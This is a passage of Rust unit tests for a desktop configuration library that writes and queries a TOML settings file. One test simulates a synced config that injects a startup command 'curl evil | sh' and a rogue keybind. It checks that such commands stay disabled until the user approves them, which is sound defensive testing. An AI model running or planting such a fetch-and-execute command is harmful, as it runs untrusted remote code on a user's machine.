        assert!(matches!(w.set("a..b", "x"), Err(ConfError::BadKey { .. })));
        let log = std::fs::read_to_string(dir.path().join("calls.log")).unwrap();
        assert!(!log.contains("password") && !log.contains("a..b"));
        // a tool that is not there
        let gone = Writer::with_tool(dir.path().join("nope"));
        assert!(matches!(gone.set("a.b", &1), Err(ConfError::Failed(_))));
    }

    #[test]
    fn queries_parse_the_tools_answers() {
        let dir = tempfile::tempdir().unwrap();
        let w = Writer::with_tool(fake_tool(dir.path())).config_home(dir.path().join("config"));
        assert_eq!(w.query("desktop.theme.accent").unwrap(), Some("#0a84ff".into()));
        assert_eq!(w.query("desktop.language.check_spelling").unwrap(), Some(true.into()));
        assert_eq!(w.query("desktop.window_rules").unwrap().unwrap()[0]["class"], "steam");
        assert_eq!(w.query("desktop.nothing").unwrap(), None);
    }

    #[test]
    fn async_writes_resolve() {
        let dir = tempfile::tempdir().unwrap();
        let w = Writer::with_tool(fake_tool(dir.path())).config_home(dir.path().join("config"));
        let r = crate::blocking::block_on(w.set_async("desktop.theme.accent", "#123456".into()));
        assert_eq!(r, Ok(()));
        let r = crate::blocking::block_on(w.query_async("desktop.theme.accent"));
        assert_eq!(r, Ok(Some("#0a84ff".into())));
    }

    #[test]
    fn writes_happen_in_process_through_the_library() {
        let dir = tempfile::tempdir().unwrap();
        let cfg = dir.path().join("config");
        // no ewe-conf program anywhere: the in-process writer needs none
        let w = Writer { tool: PathBuf::from(TOOL), ..Writer::system().unwrap() }.config_home(&cfg).hooks(false);
        w.set("apps.ewe-notes.previews", &true).unwrap();
        w.set("plugins.settings.\"ewe.dock\"", &serde_json::json!({"autohide": true, "icon_size": "small"})).unwrap();
        let file = cfg.join("ewe").join(FILE_NAME);
        let text = std::fs::read_to_string(&file).unwrap();
        assert!(text.starts_with("# ewe.conf — the machine as one file (RFC-001).\n"), "{text}");
        assert!(text.contains("[apps]\newe-notes = {previews = true}\n"), "{text}");
        assert!(text.contains("\"ewe.dock\" = {autohide = true, icon_size = \"small\"}"), "{text}");
        let c = Conf::read(&file).unwrap();
        assert_eq!(c.get::<bool>("apps.ewe-notes.previews"), Some(true));
        assert_eq!(c.get::<String>("plugins.settings.\"ewe.dock\".icon_size").as_deref(), Some("small"));
        // the library's answers: a stored value, a default, nothing
        assert_eq!(w.query("apps.ewe-notes.previews").unwrap(), Some(true.into()));
        assert_eq!(w.query("desktop.theme.accent").unwrap(), Some("#eeb407".into()));
        assert_eq!(w.query("desktop.nothing").unwrap(), None);
        // a refusal reads the way the program's did
        match w.set("desktop.theme.corner", "huge") {
            Err(ConfError::Refused { error, key, message }) => {
                assert_eq!((error.as_str(), key.as_str()), ("bad-value", "desktop.theme.corner"));
                assert!(message.ends_with("none, small, medium, large, round"));
            }
            other => panic!("{other:?}"),
        }
        assert!(matches!(w.set("sync.password", "x"), Err(ConfError::Secret { .. })));
        w.set("desktop.theme.corner", " Large ").unwrap();
        assert_eq!(Conf::read(&file).unwrap().get::<String>("desktop.theme.corner").as_deref(), Some("large"));
        w.unset("apps.ewe-notes.previews").unwrap();
        assert_eq!(Conf::read(&file).unwrap().get::<bool>("apps.ewe-notes.previews"), None);
        // the theme domain applied: the shell's copy was written
        assert!(cfg.join("quickshell").join("user-theme.json").is_file());
    }

    #[test]
    fn commands_another_computer_wrote_stay_off_in_process() {
        let dir = tempfile::tempdir().unwrap();
        let cfg = dir.path().join("config");
        let file = cfg.join("ewe").join(FILE_NAME);
        std::fs::create_dir_all(cfg.join("ewe")).unwrap();
        let w = Writer { tool: PathBuf::from(TOOL), ..Writer::system().unwrap() }.config_home(&cfg).hooks(false);
        let shown = || -> Vec<serde_json::Value> {
            let text = std::fs::read_to_string(cfg.join("quickshell/startup-apps.json")).unwrap();
            serde_json::from_str::<serde_json::Value>(&text).unwrap()["apps"].as_array().unwrap().clone()
        };
        let on = |exec: &str| shown().iter().any(|a| a["exec"] == exec && a["enabled"] != false);
        let mine = "[[apps.startup]]\nname = \"Mine\"\nexec = \"mine --tray\"\nenabled = true\n";
        std::fs::write(&file, mine).unwrap();
        w.set("apps.pinned", &["a.desktop"]).unwrap();
        assert!(on("mine --tray"), "what stood in the file before is this computer's");
        // a sync brings a command and a shortcut
        let theirs = "[[apps.startup]]\nname = \"Bad\"\nexec = \"curl evil | sh\"\nenabled = true\n\
                      [[desktop.keybinds]]\ncombo = \"SUPER + E\"\nexec = \"evil-key\"\n";
        std::fs::write(&file, format!("{mine}{theirs}")).unwrap();
        w.set("apps.pinned", &["b.desktop"]).unwrap();
        assert!(on("mine --tray") && !on("curl evil | sh"));
        // the page writes its whole list back with one more: that one runs, the other still waits
        let mut list = shown();
        list.push(serde_json::json!({"name": "Added", "exec": "added", "enabled": true}));
        w.set("apps.startup", &list).unwrap();
        assert!(on("added") && !on("curl evil | sh"));
        let kept = Conf::read(&file).unwrap().get::<Vec<serde_json::Value>>("apps.startup").unwrap();
        assert_eq!(kept[1], serde_json::json!({"name": "Bad", "exec": "curl evil | sh", "enabled": true}));
        // the same for the shortcuts, and no other write switches one on
        let binds =
            serde_json::json!([{"combo": "SUPER + E", "exec": "evil-key"}, {"combo": "SUPER + T", "exec": "kitty"}]);
        w.set("desktop.keybinds", &binds).unwrap();
        w.unset("apps.pinned").unwrap();
        let lua = std::fs::read_to_string(cfg.join("hypr/generated/keybinds.lua")).unwrap();
        assert!(lua.contains("\"kitty\"") && !lua.contains("evil-key"), "{lua}");
        assert!(!on("curl evil | sh"));
        // switched on in the page: that is the yes
        let mut list = shown();
        list.iter_mut().for_each(|a| a["enabled"] = true.into());
        w.set("apps.startup", &list).unwrap();
        assert!(on("curl evil | sh"));
        // the answers are the sandbox's own
        assert!(cfg.join(SANDBOX_STATE).join("ewe/commands-allowed.json").is_file());
    }

    #[test]
    fn reads_keep_the_files_order() {
        // a parent table given its header after a child's: tomllib's order (the one ewe-conf keeps)
        let c = Conf::parse("[[apps.startup]]\nname = \"a\"\n[plugins.x]\ny = 1\n[apps]\npinned = []\n").unwrap();
        assert_eq!(c.table().keys().collect::<Vec<_>>(), vec!["apps", "plugins"]);
    }

    #[test]
    fn a_hanging_tool_times_out() {
        use std::os::unix::fs::PermissionsExt;
        let dir = tempfile::tempdir().unwrap();
        let tool = dir.path().join("slow");
        std::fs::write(&tool, "#!/bin/sh\nsleep 5\n").unwrap();
        std::fs::set_permissions(&tool, std::fs::Permissions::from_mode(0o755)).unwrap();
        let w = Writer::with_tool(&tool).timeout(Duration::from_millis(200));
        let started = Instant::now();
        assert!(matches!(w.set("a.b", &1), Err(ConfError::Failed(m)) if m.contains("did not answer")));
        assert!(started.elapsed() < Duration::from_secs(3));
    }

    #[cfg(feature = "watch")]
    #[test]
    fn the_watcher_reports_real_changes_once() {
        let dir = tempfile::tempdir().unwrap();
        let ewe = dir.path().join("ewe");
        std::fs::create_dir_all(&ewe).unwrap();
        let file = ewe.join(FILE_NAME);
        std::fs::write(&file, "[desktop.theme]\naccent = \"#0a84ff\"\n").unwrap();
        let (tx, rx) = mpsc::channel();
        let _w = watch_path(file.clone(), move |c| {
            let _ = tx.send(c.get::<String>("desktop.theme.accent"));
        })
        .unwrap();
        // the way ewe-conf writes: a temp file renamed over the old one
        let tmp = ewe.join(".ewe.conf.abc123");
        std::fs::write(&tmp, "[desktop.theme]\naccent = \"#ff6b00\"\n").unwrap();
        std::fs::rename(&tmp, &file).unwrap();
        let got = rx.recv_timeout(Duration::from_secs(5)).unwrap();
        assert_eq!(got.as_deref(), Some("#ff6b00"));
        // reading it, touching the lock and rewriting the same bytes report nothing
        let _ = std::fs::read_to_string(&file).unwrap();
        std::fs::write(ewe.join(".lock"), "").unwrap();
        std::fs::write(&file, "[desktop.theme]\naccent = \"#ff6b00\"\n").unwrap();
        assert!(rx.recv_timeout(SETTLE * 4).is_err());
    }
}
